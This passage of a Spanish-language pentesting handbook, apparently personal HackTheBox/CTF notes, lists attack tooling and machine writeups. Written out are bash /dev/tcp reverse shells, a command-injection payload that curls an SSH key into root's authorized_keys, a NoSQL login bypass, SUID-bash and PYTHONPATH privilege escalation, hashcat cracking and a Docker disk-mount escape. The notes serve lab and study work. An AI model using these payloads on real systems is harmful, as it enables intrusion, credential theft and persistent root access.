3. `searchsploit <servicio> <version>` ([§1.5](#15-searchsploit--buscar-exploits)) o
   buscar CVE ([§11.2](#112-qué-carpeta-usar-según-la-fase)) → Exploit-DB,
   nuclei templates, Metasploit.
4. Antes de compilar, confirmar kernel/arquitectura con `uname -a` ([§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)).

**Caveats / OPSEC**
- `/proc` solo muestra los PIDs de tu **PID namespace**: dentro de un contenedor ves
  unicamente los procesos del contenedor ([§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)),
  no los del host.
- Montajes con `hidepid=1/2` o permisos restrictivos limitan que `cmdline` ajenos leas;
  los de tu propio usuario siempre son legibles.
- `cmdline` puede estar vacio en kernel threads o si el proceso reescribio `argv[0]`
  (`prctl`): ahi manda `/proc/<PID>/exe` y `/proc/<PID>/status`.
- Es enumeracion pasiva de archivos locales: no genera trafico de red, util cuando un
  escaneo activo (`nmap`) seria ruidoso.

---

# 3. Acceso / Transferencia / Cracking

## 3.1 Servidor HTTP con Python

**Qué es:** `python3 -m http.server` levanta un servidor web trivial que sirve el
directorio actual por HTTP. En pentesting se usa para **transferir archivos** entre tu
máquina (atacante) y el objetivo (o viceversa): hospedar un exploit, un script o
exfiltrar datos.

**Comando base:**
```
python3 -m http.server 80
```
- Sirve el directorio donde ejecutas el comando, en el puerto 80.
- Desde el objetivo bajas con `wget`/`curl`: `wget http://<TU_IP>:80/archivo`
- ⚠️ El puerto 80 (< 1024) requiere **root**. Si no eres root, usa uno alto:
  `python3 -m http.server 8000`

**Opciones útiles:**
- `--directory /ruta` — sirve un directorio concreto.
- `-b 0.0.0.0` — dirección de bind. Por defecto solo `localhost`; en el atacante usa
  `0.0.0.0` para que el objetivo pueda conectar desde otra IP.
- Para subir (no solo bajar) combinar con `curl -T` en el objetivo o usar `nc`/`socat`.

**Cuándo usarlo:** post-explotación / transferencia: mover tu payload al objetivo, o
exfiltrar archivos del objetivo hacia tu máquina. (En §4.1 se usa para servir la
`id_rsa.pub` que se inyecta vía command injection.)

---

## 3.2 Listener con Netcat + reverse shell

**Qué es:** `nc` (Netcat) es la "navaja suiza" de red. En modo listen (`-l`) abre un
socket que escucha conexiones entrantes: se usa para **recibir reverse shells** tras
explotar un servicio, o montar un bind shell.

**Comando base (listener):**
```
nc -nlvp 443
```
- `-n` — no resuelve DNS (usa IPs tal cual, más rápido).
- `-l` — listen mode: queda a la espera de conexiones.
- `-v` — verbose: avisa cuando llega una conexión.
- `-p 443` — puerto a escuchar (443/80/53 suelen salir en redes restringidas).

**Uso típico (reverse shell):**
1. En tu máquina levantas el listener: `nc -nlvp 443`
2. En el objetivo (ya con ejecución de comandos) disparas la conexión de vuelta:
   ```
   bash -c 'bash -i >& /dev/tcp/TU_IP/443 0>&1'
   ```
3. La shell aparece en tu terminal `nc`.

**Notas:**
- El puerto debe estar libre y alcanzable desde el objetivo.
- La versión OpenBSD de `nc` no soporta `-e`; para bind shell usa
  `mkfifo` + `nc -l -p 443 -e /bin/bash`, o directamente `ncat` (de Nmap).
- Alternativas de listener: `ncat`, `socat`, `pwncat`, o `msfconsole`
  (multi/handler, más robusto).
- Solo en entornos autorizados (CTF / lab propio).

**Cuándo usarlo:** post-explotación, cuando lograste RCE y quieres una shell
interactiva estable en vez de correr comandos sueltos.

---

## 3.3 Tratamiento de consola (upgrade a TTY)

**Qué es:** cuando recibes una reverse shell cruda con `nc` (§3.2), NO tienes una
terminal real: no funcionan Tab, flechas, Ctrl+C (mata tu listener), ni `clear`. Este
procedimiento convierte esa shell muda en una **TTY interactiva completa**.

**Procedimiento (método con `script`):**
1. En la shell cruda, lanza un pseudo-terminal:
   ```
   script /dev/null -c bash
   ```
2. Envía la shell a segundo plano con **Ctrl+Z** (tu terminal local recupera el prompt).
3. En tu terminal local (donde corre `nc`), desactiva el eco y pasa a modo raw, y
   trae el job al frente:
   ```
   stty raw -echo; fg
   ```
4. Ya dentro de la shell (foreground), reinicia el terminal y define entorno:
   ```
   reset
   export TERM=xterm
   export SHELL=bash
   ```
5. Ajusta el tamaño al de tu ventana para que no se vea cortado:
   ```
   stty rows 51 columns 189
   ```
   > Los valores `rows 51 columns 189` son del ejemplo; usa los de TU terminal.
   > Consíguelos con `stty size` en tu terminal local ANTES de empezar.

**Por qué cada paso:**
- `script /dev/null -c bash` — crea un PTY y corre bash dentro; da control de terminal real.
- `Ctrl+Z` + `stty raw -echo; fg` — tu terminal local deja de interpretar teclas (raw)
  y se las pasa directas a la shell remota; permite Ctrl+C, flechas y edición sin
  romper el listener.
- `reset` — repinta el terminal tras el cambio a raw.
- `export TERM=xterm` — apps (vim, top, clear) saben qué capacidades usar.
- `stty rows/columns` — sincroniza el tamaño de la ventana.

**Alternativa (Python):** si `script` no existe, en el paso 1 usa:
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
...y continúa desde el paso 2.

**Cuándo usarlo:** justo después de atrapar una reverse shell con `nc` (o ncat/socat).

---

## 3.4 Hashcat — crackeo de hashes

**Qué es:** hashcat es el crackeador de hashes más rápido (aprovecha GPU). Toma uno o
varios hashes y prueba contraseñas de un diccionario (o fuerza bruta) hasta que el hash
coincida. En pentesting/CTF se usa para recuperar contraseñas en texto claro a partir
de hashes volcados (`/etc/shadow`, volcados de DB, archivos de config).

**Comandos base (de los apuntes):**
Listar modos disponibles cuando no sabes el tipo de hash:
```
hashcat hash /usr/share/wordlists/rockyou.txt -O
```
> Sin `-m`, hashcat suele mostrar el listado de **modos** (`-m`) y su descripción.
> Ahí identificas el número del algoritmo (p.ej. `3200` = bcrypt).

Crackear con modo explícito:
```
hashcat hash /usr/share/wordlists/rockyou.txt -O -m 3200
```
> `-m 3200` = **bcrypt** (usado en la máquina HTB *Sea*, §6.4). `-O` = optimize
> (kernels optimizados, más rápido; requiere que el hash cumpla ciertas restricciones).

**Flags clave:**
- `-m <modo>` — tipo de hash. Modos comunes:
  - `0` MD5 · `100` SHA1 · `1400` SHA256 · `1000` NTLM (Windows)
  - `3200` bcrypt · `1800` sha512crypt (Linux `/etc/shadow`)
- `-a <ataque>` — modo de ataque: `0` diccionario (default), `1` combinator, `3` máscara.
- `-O` — optimized kernels (más rápido; limita longitud al diccionario/regla).
- `-o <archivo>` — guarda los cracks encontrados.
- `--show` — muestra los hashes ya crackeados de una sesión previa.
- `-w 3` — workload (1–4); sube si tu GPU aguanta.

**Diccionario: rockyou.txt**
- Ruta típica: `/usr/share/wordlists/rockyou.txt`.
- A menudo viene **comprimido** (`rockyou.txt.gz`): descomprimir con
  `gunzip /usr/share/wordlists/rockyou.txt.gz`.
- Diccionario de contraseñas filtradas más usado en CTF.

**Identificar el tipo de hash:**
- Prefijos: `$2y$`/`$2a$...` = bcrypt (→ `-m 3200`); `$6$` = sha512crypt;
  `$1$` = md5crypt; 32 hex sin prefijo = MD5, etc.
- `hashcat --help` lista todos los modos.

**Ejemplo (HTB *Sea*, hash bcrypt):**
1. Obtener el hash (desde shadow/DB/archivo de config).
2. `hashcat -m 3200 -O hash /usr/share/wordlists/rockyou.txt`
3. Ver resultado: `hashcat -m 3200 --show hash`

**Pitfalls:**
- **bcrypt (`-m 3200`) es LENTO de propósito** (costo alto) → usa GPU; en CPU tarda mucho.
- Sin `-m`, algunas versiones no asumen MD5 y dan error o listan modos. Pon `-m` siempre.
- `-O` falla si la contraseña supera cierta longitud; quítalo si ves error.
- rockyou.gz sin descomprimir → "No such file". Descomprime primero.

**Cuándo usarlo:** tras obtener hashes en post-explotación / escalada, para revelar
contraseñas y reusarlas (SSH, sudo, web admin).

---

# 4. Explotación web

## 4.1 Inyección de comandos (Command Injection)

**Qué es:** la inyección de comandos ocurre cuando una app pasa entrada del usuario
directamente a un shell del sistema (`system()`, `os.system()`, `exec()`, backticks)
sin saneamiento. El atacante encadena sus propios comandos al comando legítimo. En la
máquina HTB *Sea* (§6.4) un **dashboard de admin que corre como root** ejecuta comandos
del sistema → RCE directa como root.

**Dónde ocurre (ej. dashboard):** panel web que "ejecuta un comando" por ti (ping,
whoami, status) y concatena tu input: `system("ping " + inputUsuario)`. El input viaja
en una petición HTTP; inspeccionándola con **Burp Suite** (§4.2) ves el parámetro y cómo
se refleja → detectas que puedes inyectar.

**Técnicas (de los apuntes):**

**Encadenar y comentar lo que sobra (`#`):**
El dashboard suele añadir un operador o comando al final (p.ej. `| whoami` de rella, o
`; ping x`). Lo **neutralizas con `#`** (comentario de shell):
```
cat /etc/passwd; whoami # |
```
> El `;` separa comandos; `whoami` corre; el `#` comenta el `|` que la app concatenaba
> atrás, evitando romper la sintaxis. Lees `/etc/passwd` y confirmas el usuario (root)
> → RCE confirmada.

**URL-encoding para burlar filtros (truco JS):**
Si el input pasa por JS o un WAF que filtra `&`, `|`, `;`, los **codificas**. Truco de
voz-a-texto corregido (codificar todos los `&` de la URL actual):
```
window.location.href = window.location.href.replace(/&/g, "%26");
```
> `replace(/&/g, "%26")` cambia cada `&` por su forma URL-encoded `%26`, para que el
> navegador/WAF no lo trate como separador de parámetros. Úsalo para empaquetar payloads
> (`;`, `|`, `/` → `%3B %7C %2F`) cuando un filtro los bloquea.

**Escritura de clave SSH → root persistente (authorized_keys):**
Si el dashboard corre como **root**, inyectas un comando que descarga tu clave pública
y la deja en `authorized_keys` de root:
```
cat /etc/passwd; curl http://TU_IP/id_rsa.pub -o /root/.ssh/authorized_keys #
```
> `curl` baja tu `id_rsa.pub` (hospedada en tu `python3 -m http.server`, §3.1) y la
> escribe en `/root/.ssh/authorized_keys`. Ahora puedes `ssh root@objetivo` sin
> contraseña → acceso root persistente. El `#` comenta lo que la app añada.

**Generar tu par de claves (ssh-keygen):**
```
ssh-keygen -t ed25519 -f ./id_rsa
```
> Crea `id_rsa` (privada) e `id_rsa.pub` (pública). Sirves la `.pub` con el servidor
> HTTP y la inyectas como arriba.

**Cadena completa (HTB *Sea*, resumen):** (ver §6.4) wfuzz descubre el dashboard →
Burp detecta inyección → `cat /etc/passwd; whoami # |` confirma RCE root → extraes
hashes → `hashcat -m 3200` los crackea → inyectas tu `id_rsa.pub` en
`/root/.ssh/authorized_keys` (curl) → `ssh root@objetivo` → cambias el password de
root y lees la flag.

**Prevención (para tus propias apps):** nunca pasar input de usuario a un shell; usa
APIs de lenguaje (exec con argumentos separados, sin concatenar strings). Lista blanca
de comandos/parámetros; escapa metadatos (`; | & $ ( ) < >`). Corre el servicio con el
menor privilegio posible (NO root en el dashboard).

**Cuándo usarlo:** fase de explotación web, al encontrar un panel que "corre comandos"
o cualquier endpoint que refleje ejecución de sistema.

---

## 4.2 Burp Suite + FoxyProxy (interceptar tráfico)

**Qué es:** Burp Suite es un proxy de interceptación para auditar web: se pone en medio
de tu navegador y el objetivo, capturando/modificando cada petición y respuesta. En
pentesting se usa para **analizar cómo viaja la información** (parámetros, headers,
cookies) y probar inyecciones a mano.

**FoxyProxy (enrutar el navegador por Burp):**
- Instalas la extensión **FoxyProxy** en el navegador y agregas un proxy que apunte a
  Burp (por defecto `127.0.0.1:8080`).
- Activas ese proxy en FoxyProxy para que **todo el tráfico del navegador pase por
  Burp**; así interceptas las peticiones a la web objetivo.
- En Burp habilitas **Proxy → Intercept** para capturarlas y reenviarlas modificadas.

**Cuándo usarlo:** para inspeccionar el login/forms, detectar tecnologías y manualmente
inyectar (NoSQL §4.3, command injection §4.1, XSS). Es el paso previo a varias
explotaciones web del manual.

---

## 4.3 NoSQL injection (login Node.js)

**Contexto:** al interceptar el login con Burp (§4.2) detectas que la tecnología es
**Node.js** (p.ej. Express + MongoDB). Los logins en Node/Mongo suelen armar la consulta
con objetos JS en lugar de SQL → vulnerables a **NoSQL injection**.

**Qué es:** la NoSQL injection manipula los operadores del documento de consulta (p.ej.
`$ne`, `$gt`, `$regex`) para saltarse la autenticación. Ejemplo clásico de payload en el
body JSON del login:
```json
{"username": {"$ne": "x"}, "password": {"$ne": "x"}}
```
- `$ne` ("not equal") hace que la condición sea siempre verdadera → autenticación
  exitosa sin credenciales válidas.
- También funciona con el operador OR/range: `{"username": "admin", "password": {"$gt": ""}}`.

**Detección:** Burp muestra el login mandando un JSON/objeto; si es Node.js/Mongo, prueba
operadores NoSQL en lugar de `' OR 1=1 --` (que es SQL).

**Referencia:** HackTricks (§4.5) tiene la cheatsheet completa de NoSQL injection.

**Cuándo usarlo:** en formularios de login cuya tecnología (Burp/WhatWeb) es Node.js o
cualquier backend NoSQL (MongoDB, CouchDB, etc.).

---

## 4.4 Inyección en PDF

**Contexto:** cuando la app genera PDFs a partir de datos del usuario (facturas, reportes,
"download as PDF"), suele haber **inyección en PDF**: el motor de render (HTML→PDF, p.ej.
wkhtmltopdf, headless Chrome, TCPDF) interpreta HTML/URLs que controlas.

**Vectores típicos:**
- **SSRF / LFI:** forzar el PDF a incluir archivos locales o URLs internas
  (`file:///etc/passwd`, `http://127.0.0.1:port/`) → fuga de datos en el PDF resultante.
- **XSS en el PDF:** inyectar HTML/JS que se renderiza dentro del documento.
- **XXE / templates:** si el motor usa plantillas XML, inyección de entidades externas.

**En la máquina de práctica:** se vuelve a consultar **HackTricks (§4.5)** porque existe
una inyección en PDF; allí se busca el payload exacto según el motor detectado
(XXE, SSRF en `wkhtmltopdf`, etc.). Del PDF/decodificación (§2.2 base64) sale uno de los
archivos que contiene una de las **contraseñas**.

**Cuándo usarlo:** ante cualquier funcionalidad "generar PDF" que tome input del usuario.

---

## 4.5 HackTricks (página de apoyo)

**Qué es:** [HackTricks](https://book.hacktricks.xyz) es la wiki de referencia de
técnicas de pentesting/red team. Se usa como **página de apoyo** para buscar el payload
exacto de lo que detectaste:
- NoSQL injection (§4.3) — operadores y bypasses.
- Inyección en PDF (§4.4) — XXE/SSRF según el motor.
- Escalada de privilegios Linux/Windows, tunneling, fuzzing, etc.

**Uso:** al identificar una tecnología/vulnerabilidad (login Node.js, PDF generator,
permiso sudo raro), vas a HackTricks y copias el exploit/payload documentado.

---

# 5. Movimiento / persistencia / túneles

## 5.1 Túneles y reenvío de puertos con SSH

**Qué es:** el reenvío de puertos (port forwarding) de SSH hace llegar un puerto de una
máquina remota a tu máquina local (o viceversa) por el túnel cifrado. En pentesting se
usa para alcanzar servicios que solo escuchan en `localhost` del objetivo (no expuestos)
o para pivotar.

**Reenvío local (`-L`): traer un puerto remoto a tu máquina:**
```
ssh <user>@<ip> -L 8081:127.0.0.1:8080
```
> `tu_local:8081` → (túnel SSH) → `127.0.0.1:8080` en el objetivo. Tras conectar,
> abres `http://127.0.0.1:8081` en TU máquina y hablas con el servicio que en el
> objetivo solo está en localhost:8080.
- Útil cuando `ss -nltp` en el objetivo muestra el servicio en `127.0.0.1` (no
  `0.0.0.0`) y no puedes tocarlo directamente.
- Múltiples: `-L 8081:127.0.0.1:8080 -L 3306:127.0.0.1:3306`.

**Verificar puertos en TU máquina (`lsof`):**
```
lsof -i :8081
```
> Confirma que el túnel/local listener está escuchando en ese puerto y en qué interfaz.
> `lsof -i` lista todas las conexiones de red activas. Útil para depurar por qué no
> conecta el túnel o la reverse shell.

**Listar puertos en el OBJETIVO (`ss`):**
```
ss -nltp
```
> En el objetivo: muestra servicios y en qué interfaz escuchan (`127.0.0.1` = solo
> local → necesitas túnel; `0.0.0.0` = todas las interfaces). Filtra: `ss -nltp | grep 3306`.

**Variantes:**
- Reenvío remoto (`-R`): abrir un puerto en el objetivo que apunte a tu máquina (útil
  para traer una shell/servicio hacia afuera cuando el firewall bloquea entrada).
- Proxy dinámico (`-D 9050`): SOCKS para rutear tráfico por el túnel (pivoting).

**Pitfalls:**
- El puerto local debe estar libre; si 8081 está ocupado, usa otro.
- El túnel vive mientras dure la sesión SSH; al cerrarla, se cierra.
- Si el servicio del objetivo escucha en `127.0.0.1` y NO haces túnel, desde tu máquina
  `curl http://objetivo:8080` fallará (no expuesto). Usa `-L`.

**Cuándo usarlo:** para alcanzar paneles/DB/servicios del objetivo que no están
expuestos a la red, o para pivotar hacia redes internas.

---

# 6. Writeups (máquinas resueltas)

## 6.1 Escalada a root vía Docker y montar sda2

**Resumen:** máquina tipo CTF/lab (usuario `<usuario>`). El camino a root fue aprovechar
que el entorno corre **dentro de Docker** y el disco de la máquina host queda accesible
como dispositivo de bloque. Montando esa partición desde el contenedor se lee el
filesystem del host y se extrae la credencial.

**Pasos:**
1. **Enumeración inicial** (§2.1): `id` mostró al usuario en el grupo **`sudo` (gid 27)**
   → escalada a root dentro del contenedor vía `sudo`.
2. **Localizar Docker**: ubicar dónde está montado/expuesto Docker (socket
   `/var/run/docker.sock` o volúmenes) para operar sobre el host desde el contenedor.
3. **Montar `sda2` dentro del Docker**: ya como root, montar la partición `sda2` (disco
   de la máquina) dentro del contenedor:
   ```
   mount /dev/sda2 /mnt/mounted
   ```
   Tras montarlo, el contenido del disco del host queda en `/mnt/mounted`.
4. **Leer la data del disco duro**: con `sda2` montado, se accede a TODO el contenido
   del disco de la máquina (no solo al aislamiento del contenedor).
5. **Obtener la contraseña del usuario**: dentro de esa data del disco venía la
   contraseña del usuario (en algún archivo/backup/config del host).

**Por qué funcionó:** el contenedor Docker tenía acceso al dispositivo de bloque del
host, permitiendo montar `sda2` y **escapar del aislamiento** hacia el filesystem del
host. Al ser root en el contenedor y poder montar el disco del host, se leyó información
sensible.

**Lecciones:**
- Si estás en un contenedor Docker con privilegios (root + acceso a dispositivos), el
  host NO está aislado: puedes montar sus particiones.
- Siempre enumerar `id`/grupos en la shell inicial (sudo, docker, etc.).
- Buscar el socket de Docker (`/var/run/docker.sock`) y dispositivos de bloque
  (`ls /dev/sd*`, `fdisk -l`) para ver qué discos hay.
- Tras montar la partición, revisar `/etc/shadow`, backups, historiales
  (`.bash_history`, `.zsh_history`) y archivos de config con credenciales.

---

## 6.2 Alert (HTB) — estrategia sxc

> Nota: apuntes de campo (voz-a-texto). Conviene una pasada de limpieza/verificación al
> rehacer la máquina.

**Resumen:** máquina **Alert** de HackTheBox resuelta con la estrategia que <usuario>
etiqueta como **sxc**. Combina fuerza bruta de rutas web (Gobuster) + un vector donde un
"admin" (bot) visita una URL que le pasas, y la respuesta viene codificada en base64. De
ahí se llega a la config de Apache y a `/etc/passwd` para extraer credenciales de un
subdominio.

**Pasos:**
1. **Enumeración web con Gobuster** (§1.4):
   ```
   gobuster dir -u http://alert.htb \
     -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
     -x php -t 200 -r --append-domain
   ```
   - Fuerza bruta de rutas/archivos `.php` con SecLists.
   - `--append-domain` + `-t 200 -r` ayudan a enumerar el subdominio.
2. **El admin visita tu URL (vector de petición):** mandas un script/petición para que
   el admin te dé un link, y ese script manda una petición al servidor dado de alta en el
   **puerto 80**, pero la info va **codificada en base64**.
3. **Decodificar la respuesta base64** (ver §2.2):
   ```
   echo -n "<info>" | base64 -d; echo
   ```
   - `<info>` = el bloque base64 que devolvió la petición. `base64 -d` lo decodifica.
4. **Leer la configuración de Apache:** archivo
   `/etc/apache2/sites-available/000-default.conf` — define el virtualhost / subdominio
   y la autenticación que pide.
5. **Obtener usuarios y contraseñas con `/etc/passwd`:** revela usuarios y (vía el flujo
   de la máquina) sus contraseñas / hashes asociados.
6. **Consolidar acceso al subdominio:** se obtiene el **subdominio** y, con la config de
   Apache, el **usuario y contraseña** que pide ese subdominio → acceso a la siguiente
   fase (y a root de la máquina).

**Lecciones:**
- Gobuster con `-x php` y `--append-domain` es clave para máquinas con vhosts.
- Siempre decodificar base64 sospechoso (`echo -n "..." | base64 -d`).
- Revisar `/etc/apache2/sites-available/*.conf` y `/etc/passwd` al enumerar web.

---

## 6.3 XSS → os.system RCE → SUID bash

> Nota: apuntes de campo (voz-a-texto). Pasos reconstruidos por <usuario>; conviene pasada
> de limpieza/verificación al rehacer la máquina.

**Resumen:** máquina (CTF/lab) con app web vulnerable a **XSS** y, más crítico, a
**command injection** porque el backend ejecuta comandos con `os.system`. Cadena:
Gobuster → Burp → RCE vía os.system → reverse shell → enumeración (`id` / `sudo -l`) →
privesc con **SUID bash** (`chmod u+s /bin/bash` + `bash -p`) para shell de root.

**Pasos:**
1. **Enumeración de rutas con Gobuster** (§1.4):
   ```
   gobuster dir -u http://<IP>:<PORT>/ \
     -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
     -t 200
   ```
2. **Burp Suite** (§4.2): interceptar/modificar la petición para inyectar el comando
   aprovechando el parámetro vulnerable (XSS / command injection).
3. **Command injection vía `os.system`:** el backend corre comandos con `os.system`, así
   que la entrada del usuario llega al shell del servidor. Se inyecta un reverse shell.
4. **Reverse shell** (§3.2):
   - Listener: `nc -nlvp 443`
   - Payload al servidor vulnerable: `bash -c "bash -i >& /dev/tcp/10.10.10.7/443 0>&1"`
   - **URL-encode** el comando para que el app / `os.system` lo interprete dentro de la
     petición HTTP.
5. **Enumeración post-explotación** (§2.1): `id` → a qué grupo/usuario perteneces;
   `sudo -l` → qué puedes ejecutar como root.
6. **Privesc a root (SUID bash):**
   - Encuentras un script que corre con privilegios (root) y que puedes modificar.
   - Le agregas: `chmod u+s /bin/bash` → deja `/bin/bash` con el bit SUID.
   - Lanzas shell privilegiada: `bash -p` → shell de root.

**Lecciones:**
- `os.system` / `subprocess` sin filtros = RCE; URL-encode al meter el payload en HTTP.
- Reverse shell: `nc -nlvp <port>` + `bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"`.
- Enumerar SIEMPRE `id` y `sudo -l` tras la shell.
- Privesc clásica SUID bash: `chmod u+s /bin/bash` en un script root-run, luego `bash -p`.

---

## 6.4 Sea (HTB) — dashboard root RCE

> ⚠️ Notas de campo: limpiar al rehacer la máquina (IPs, nombres, rutas específicas del
> lab). El flujo es genérico y sirve de plantilla.

**Resumen del vector:** máquina Linux con un **dashboard de administración web que corre
como root y ejecuta comandos del sistema**. Encadenando fuzzing → inyección de comandos
→ crackeo de hashes → escritura de clave SSH → acceso root → flag.

**Pasos:**
1. **Descubrir el panel (fuzzing)** — `wfuzz` (§1.3):
   ```
   wfuzz -c -t 200 --hc=404 -w <diccionario> http://sea.htb/FUZZ
   ```
   Encuentra la ruta del dashboard de admin oculto.
2. **Detectar inyección (Burp Suite)** (§4.2): la petición del dashboard revela que el
   parámetro se pasa a un comando del sistema. Interceptas con Burp y pruebas inyección.
3. **Confirmar RCE como root:**
   ```
   cat /etc/passwd; whoami # |
   ```
   El `#` comenta el operador que añade la app. `whoami` → `root`.
4. **Obtener y crackear hashes de usuarios** — son **bcrypt** (§3.4):
   ```
   hashcat -m 3200 -O hash /usr/share/wordlists/rockyou.txt
   ```
   Se obtiene la contraseña en claro.
5. **Acceso root persistente vía SSH (inyección)** — generas tu clave (§4.1):
   ```
   ssh-keygen -t ed25519 -f ./id_rsa
   ```
   La sirves con `python3 -m http.server 80` (§3.1) y la inyectas en el dashboard (que
   corre como root):
   ```
   cat /etc/passwd; curl http://TU_IP/id_rsa.pub -o /root/.ssh/authorized_keys #
   ```
   Ahora `ssh root@sea.htb` entra sin password.
6. **Cambiar password de root y leer flag:**
   ```
   passwd root          # desde la shell root vía SSH
   cat /root/root.txt   # (o la ruta de la flag)
   ```

**Lecciones:**
- Un dashboard que "corre comandos" como root es RCE trivial: priorízalo.
- bcrypt es lento de crackear → confirma el modo (`-m 3200`) y usa GPU.
- authorized_keys como vector de persistencia: escribir en el de root da SSH root sin
  tocar el password.

---

### 6.5 FTP anónimo (HTB) — flag desde archivo

**Resumen:** máquina HTB con servicio **FTP vulnerable**. El acceso anónimo (que HTB habilita por defecto, sin contraseña) permite descargar un archivo que contiene la bandera.

**Pasos:**
1. **Escaneo de puertos:** se identifica el servicio FTP abierto y se obtiene la tecnología/banner del servicio.
2. **Conexión anónima:** HTB acepta login `anonymous` sin contraseña por defecto.
   ```
   ftp <IP>
   Name: anonymous
   Password: anonymous   # o vacío
   ```
3. **Descarga del archivo:** dentro del FTP se encuentra un archivo (referido como "gente") que se transfiere al equipo local.
4. **Obtención de la bandera:** la flag se obtiene a partir de ese archivo.

> Nota: el archivo con "gente" es el pivote del reto; revisarlo entrega la flag.

## 6.6 Admirer (HTB) — Adminer + PYTHONPATH hijack → SUID bash

Writeup mixto de técnicas eWPT / OSWE / OSCP: enumeración web, abuso de
**Adminer** para volcar el código fuente del sitio con `LOAD DATA LOCAL INFILE`,
y escalada de privilegios por **secuestro de `PYTHONPATH`** hasta una bash SUID.

> ⚠️ Solo en máquinas de laboratorio/CTF autorizadas.

### 6.6.1 Web: callback HTTP, enumeración y fuzzing

Montar un servidor HTTP para recibir el callback (por ejemplo, desde un XSS
almacenado que carga contenido remoto):

```bash
python3 -m http.server 80
```

Payload para que la víctima llame a tu IP (inyección de `<script>`):

```html
<script src=<tu-ip>></script>
```

Enumeración de rutas/tech web con scripts NSE de nmap:

```bash
nmap --script http-enum -p80 <ip> -oN webScan
```

Fuzzing de rutas con **wfuzz** (oculta los 404 con `--hc 404`):

```bash
wfuzz -c --hc=404 -t 200 -w <wordlist SecLists> <url>/FUZZ
```

Fuzzing filtrando por extensión (payload doble `FUZZ.FUZ2Z` + lista de extensiones):

```bash
wfuzz -c --hc=404 -t 200 -w <wordlist SecLists> -z list,php-html-txt <url>/FUZZ.FUZ2Z
```

Por fuerza bruta se descubre un panel con nombre similar a **adminer**.

### 6.6.2 Adminer → LOAD DATA LOCAL INFILE (volcado de index.php)

Una vez dentro de Adminer, se crea una base de datos y un usuario con todos los
privilegios (desde la consola SQL de Adminer o el servidor MySQL):

```sql
USE Pwned;
CREATE USER 'pwned'@'<ip-victima>' IDENTIFIED BY '<password>';
GRANT ALL ON Pwned.* TO 'pwned'@'<ip-victima>';
```

Para exfiltrar el código fuente del sitio (`/var/www/html/index.php`) se usa la
carga local de archivos de MySQL:

```sql
LOAD DATA LOCAL INFILE '/var/www/html/index.php'
INTO TABLE <database>.<table>;
```

Esto vuelca el contenido de `index.php` en la tabla `<database>.<table>`; luego
se hace `SELECT` para leer el código (equivalente a leer el archivo a través de
la base de datos).

### 6.6.3 Escalada: PYTHONPATH hijack → SUID bash

Revisar qué puede ejecutar con sudo:

```bash
sudo -l
```

Inspeccionar las rutas de importación de Python (py2 y py3):

```bash
python -c 'import sys; print sys.path'        # py2
python3 -c "import sys; print(sys.path)"      # py3
```

La máquina permite setear variables de entorno, así que se apunta `PYTHONPATH` a
`/tmp` (queda PRIMERO en `sys.path`):

```bash
export PYTHONPATH=/tmp
python3 -c "import sys; print(sys.path)"      # confirma que /tmp sale primero
```

Crear en `/tmp` un módulo `.py` que secuestra la importación (el script de admin
hace `import <modulo>` y cargará el nuestro primero):

```python
import os
os.system('chmod u+s /bin/bash')
```

Ejecutar el script del sistema con sudo y `PYTHONPATH` apuntando a `/tmp`:

```bash
sudo PYTHONPATH=/tmp /opt/scripts/admin_tasks.sh
```

El `.py` malicioso en `/tmp` se importa antes que el legítimo → fija el bit SUID
en `/bin/bash`. Luego:

```bash
bash -p      # shell con SUID -> root
```


## 6.7 Analytics (eWPT) — Docker fingerprinting + fuzzing + proxies

Máquina **Analytics** (eWPT): técnicas de recon de contenedores, fuzzing de subdominios,
proxy de Burp en `requests` y captura de tráfico ICMP.

### 6.7.1 Fingerprinting de Docker y fuzzing de subdominios
- Al sacar el **codename** del SO y los *hits* que devuelve, se puede intuir que se está
  empleando **Docker** (imágenes base con codename conocido).
- Fuzzing de subdominios/vhost con `wfuzz` inyectando `Host: FUZZ.<dominio>`:

```bash
wfuzz -c -t 200 --hw=10 -w <Diccionario secLists> -H "Host: FUZZ.<dominio>" http://<dominio>/
```

### 6.7.2 Proxy de Burp en peticiones Python
Para enrutar `requests` por Burp (u otro proxy) se pasa el dict `proxies`:

```python
burp = {'http': 'http://localhost:8080', 'https': 'http://localhost:8080'}
request = requests.post(url, json=payload, headers=headers, proxies=burp)
```

### 6.7.3 Captura de paquetes ICMP con tcpdump
```bash
tcpdump -i <interfaz> icmp -n
# en otra terminal:
ping -c 1 <ip_destino>
```

### 6.7.4 Detección de contenedor y recolección de secretos
- `hostname` y `ip a` revelan si estamos dentro de un contenedor (red 172.x, hostname aleatorio).
- Dentro del contenedor, `env` lista **todas las variables de entorno** → a menudo
  contienen usuario/contraseña que luego sirven para un acceso SSH.
- `uname -a` da el kernel/SO → sobre esa versión se busca la vulnerabilidad o exploit adecuado
  y se explota la máquina.

---

## 6.8 Antique (HTB) — SNMP + telnet + DirtyPipe + chisel + CUPS

Máquina **Antique**: enumeración SNMP, reversa por telnet/printer, escalada con
**DirtyPipe (CVE-2022-0847)**, túnel con **chisel** y RCE vía **CUPS**.

### 6.8.1 Escaneo UDP y enumeración SNMP
```bash
nmap -sU --top-ports 100 --open -T5 -v -n <ip>
```
Si el servicio es **SNMP**:
```bash
snmpwalk -c public -v2c <ip>            # comunidad por defecto "public"
apt install snmp-mibs-downloader
# editar /etc/snmp/snmp.conf y comentar:  #mibs :
snmpwalk -c public -v2c <ip> 1          # el "1" da mas info; suele devolver datos hex
```
Decodificar la data hexadecimal:
```bash
echo "<hexadecimal_data>" | xargs | xxd -ps -r
```

### 6.8.2 Telnet → reverse shell
La máquina corre **telnet**; con la contraseña decodificada se conecta. Por la impresora
se podían ejecutar comandos con `exec`:
```bash
exec bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'
```
Del lado del atacante, en escucha:
```bash
nc -nlvp 443
```
Mejorar la consola (TTY):
```bash
which python3
python -c 'import pty; pty.spawn("/bin/bash")'
```
Enumerar puertos y servicios locales:
```bash
netstat -nat
curl http://<ip>:<port>      # comprobar si hay servicio web
```

### 6.8.3 Escalada con DirtyPipe (CVE-2022-0847)
```bash
which gcc                                          # comprobar compilador
# clonar https://github.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit
